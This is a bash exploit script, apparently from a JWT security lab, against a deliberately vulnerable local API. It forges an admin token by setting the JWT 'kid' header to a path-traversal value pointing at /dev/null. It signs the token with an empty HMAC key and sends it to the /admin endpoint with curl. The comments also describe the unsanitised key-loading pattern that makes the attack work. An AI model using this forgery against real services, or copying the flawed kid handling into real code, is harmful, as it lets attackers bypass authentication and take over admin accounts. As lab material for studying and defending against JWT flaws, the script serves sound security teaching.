#!/usr/bin/env bash
# Attack #4 — kid header injection (path traversal)
#
# The vulnerable verifier loads its HMAC secret from disk using the token's
# `kid` header with no sanitization:  readFile(join("keys/store", kid)).
# Pointing `kid` at /dev/null makes the server HMAC with an empty key, which
# an attacker can easily reproduce to forge any token.
#
# Target: vulnerable-api (default :4000).
set -euo pipefail
BASE="${BASE:-http://localhost:4000}"

b64url() { openssl base64 -A | tr '+/' '-_' | tr -d '='; }

# Walk out of the store dir to /dev/null → empty key bytes.
KID="../../../../../../../../../dev/null"
HEADER=$(printf '{"alg":"HS256","typ":"JWT","kid":"%s"}' "$KID" | b64url)
NOW=$(date +%s); EXP=$((NOW + 3600))
PAYLOAD=$(printf '{"sub":"admin","role":"admin","iat":%s,"exp":%s,"iss":"jwtseclab-vuln","aud":"jwtseclab-clients"}' "$NOW" "$EXP" | b64url)

# Empty HMAC key.
SIG=$(printf '%s' "${HEADER}.${PAYLOAD}" | openssl dgst -sha256 -mac HMAC -macopt 'key:' -binary | b64url)
TOKEN="${HEADER}.${PAYLOAD}.${SIG}"

echo "[+] Forged token (kid points outside key store):"
echo "$TOKEN"
echo
echo "[+] Calling /admin:"
curl -sS -H "Authorization: Bearer ${TOKEN}" "${BASE}/admin"
echo
